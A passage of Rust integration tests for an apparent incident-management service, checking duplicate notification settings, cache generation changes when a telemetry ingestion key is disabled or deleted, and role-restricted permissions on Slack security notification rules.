        json!({ "userEmailId": own_email.to_string(), "userSmsId": own_sms.to_string() }),
    ] {
        h.service
            .create(rules, rule(h.user_id, methods), &owner, vec![])
            .await?;
    }
    assert_eq!(count_rules(h.user_id).await?, 2);

    // A person has one setting per event.
    let event = "Send incident created notification when I am the owner of the incident";
    let setting = || {
        row(json!({
            "projectId": project,
            "userId": h.user_id.to_string(),
            "eventType": event,
            "alertByEmail": true,
        }))
    };
    h.service
        .create(settings, setting(), &owner, vec![])
        .await?;
    let second = h.service.create(settings, setting(), &owner, vec![]).await;
    assert!(
        matches!(&second, Err(DbError::BadData(m)) if *m == format!("Notification setting for {event} already exists for this user.")),
        "{second:?}"
    );
    let (settings_kept,): (i64,) = sqlx::query_as(
        "SELECT COUNT(*) FROM \"UserNotificationSetting\" WHERE \"userId\" = $1 AND \"eventType\" = $2 AND \"deletedAt\" IS NULL",
    )
    .bind(h.user_id)
    .bind(event)
    .fetch_one(&pool)
    .await?;
    assert_eq!(settings_kept, 1);
    Ok(())
}

// ---------------------------------------------------------------------------
// TelemetryIngestionKey: a change or a delete starts a new generation
// ---------------------------------------------------------------------------

#[tokio::test]
async fn an_ingestion_key_changed_or_deleted_starts_a_new_generation_every_ingest_reads(
) -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let tbl = table("TelemetryIngestionKey")?;
    let root = InteractionProps::root();
    let made = h
        .service
        .create(
            tbl,
            row(json!({ "projectId": h.project_id.to_string(), "name": "Collector" })),
            &root,
            vec![],
        )
        .await?;
    let id = Uuid::parse_str(made.record.get("_id").and_then(Value::as_str).ok_or("id")?)?;
    // The generation every ingest process reads the key under, kept in Valkey.
    let generation_key = format_cache_key(
        "telemetry-ingestion-key-generation",
        &id.to_string().to_lowercase(),
    );
    assert_eq!(
        ou_model_hooks::resource_defaults::TELEMETRY_INGESTION_KEY_GENERATION_NAMESPACE,
        "telemetry-ingestion-key-generation"
    );
    assert_eq!(h.cache.get(&generation_key).await?, None);

    // Turning the key off starts a new generation.
    h.service
        .update_by(
            tbl,
            UpdateBy::by_id(id, row(json!({ "isEnabled": false })), owner_props(&h)),
        )
        .await?;
    let after_update = h.cache.get(&generation_key).await?.ok_or("no generation")?;

    // So does deleting it.
    h.service
        .delete_by(tbl, DeleteBy::by_id(id, owner_props(&h)))
        .await?;
    let after_delete = h.cache.get(&generation_key).await?.ok_or("no generation")?;
    assert_ne!(after_update, after_delete);
    Ok(())
}

/// A Security Case or Security Hunt rule posts security cases, or what hunts find, to the
/// channels it names, so it is set up, changed and deleted only by a role that may create a
/// security playbook (`WorkspaceNotificationRuleService.assertMaySetUpSecurityRules`); every
/// other rule stays open to whoever may set up rules.
#[tokio::test]
async fn a_rule_that_posts_security_data_is_set_up_only_by_a_security_role() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let tbl = table("WorkspaceNotificationRule")?;
    let project = h.project_id.to_string();
    let member = member_props(&h, h.other_user_id, &[]);
    let security_admin = member_props(&h, h.user_id, &["SecurityAdmin"]);
    let rule = |name: &str, event_type: &str| {
        row(json!({
            "projectId": project,
            "name": name,
            "eventType": event_type,
            "workspaceType": "Slack",
            "notificationRule": {
                "shouldPostToExistingChannel": true,
                "existingChannelNames": "security",
            },
        }))
    };
    let case_words = "A Security Case rule posts security cases to Slack and Microsoft Teams, so it takes a role that may set up security playbooks, such as Project Owner, Project Admin or Security Admin.";
    let hunt_words = "A Security Hunt rule posts what hunts find to Slack and Microsoft Teams, so it takes a role that may set up security playbooks, such as Project Owner, Project Admin or Security Admin.";

    for (event_type, words) in [("Security Case", case_words), ("Security Hunt", hunt_words)] {
        let refused = h
            .service
            .create(tbl, rule("member's", event_type), &member, vec![])
            .await;
        assert!(
            matches!(&refused, Err(DbError::NotAuthorized(m)) if m == words),
            "{event_type}: {refused:?}"
        );
    }
    let (written,): (i64,) = sqlx::query_as(
        "SELECT COUNT(*) FROM \"WorkspaceNotificationRule\" WHERE \"projectId\" = $1",
    )
    .bind(h.project_id)
    .fetch_one(&pool)
    .await?;
    assert_eq!(written, 0, "no refused rule was written");

    // A rule about incidents is the member's to set up; a security case rule the Security Admin's.
    let incidents = h
        .service
        .create(tbl, rule("incidents", "Incident"), &member, vec![])
        .await?;
    let cases = h
        .service
        .create(tbl, rule("cases", "Security Case"), &security_admin, vec![])
        .await?;
    let id_of = |created: &PgRow| -> Result<Uuid, String> {
        created
            .get("_id")
            .and_then(Value::as_str)
            .and_then(|id| Uuid::parse_str(id).ok())
            .ok_or_else(|| "no _id".to_string())
    };
    let (incidents_id, cases_id) = (id_of(&incidents.record)?, id_of(&cases.record)?);

    // The member may neither turn their own rule into one that posts security cases, nor change
    // or delete the Security Admin's; nothing of either changes.
    let turned = h
        .service
        .update_one_by_id(
            tbl,
            incidents_id,
            row(json!({ "eventType": "Security Case" })),
            None,
            &member,
        )
        .await;
    assert!(
        matches!(&turned, Err(DbError::NotAuthorized(m)) if m == case_words),
        "{turned:?}"
    );
    let renamed = h
        .service
        .update_one_by_id(
            tbl,
            cases_id,
            row(json!({ "name": "mine now" })),
            None,
            &member,
        )
        .await;
    assert!(
        matches!(&renamed, Err(DbError::NotAuthorized(m)) if m == case_words),
        "{renamed:?}"
    );
    let deleted = h
        .service
        .delete_one_by_id(tbl, cases_id, false, &member)
        .await;
    assert!(
        matches!(&deleted, Err(DbError::NotAuthorized(m)) if m == case_words),
        "{deleted:?}"
    );
    let stored: Vec<(String, String)> = sqlx::query_as(
        "SELECT name, \"eventType\" FROM \"WorkspaceNotificationRule\" WHERE \"projectId\" = $1 AND \"deletedAt\" IS NULL ORDER BY name",
    )
    .bind(h.project_id)
    .fetch_all(&pool)
    .await?;
    assert_eq!(
        stored,
        vec![
            ("cases".to_string(), "Security Case".to_string()),
            ("incidents".to_string(), "Incident".to_string()),
        ]
    );

    // The Security Admin changes and deletes it.
    h.service
        .update_one_by_id(
            tbl,
            cases_id,
            row(json!({ "name": "all cases" })),
            None,
            &security_admin,
        )
        .await?;
    h.service
        .delete_one_by_id(tbl, cases_id, false, &security_admin)
        .await?;
    Ok(())
}
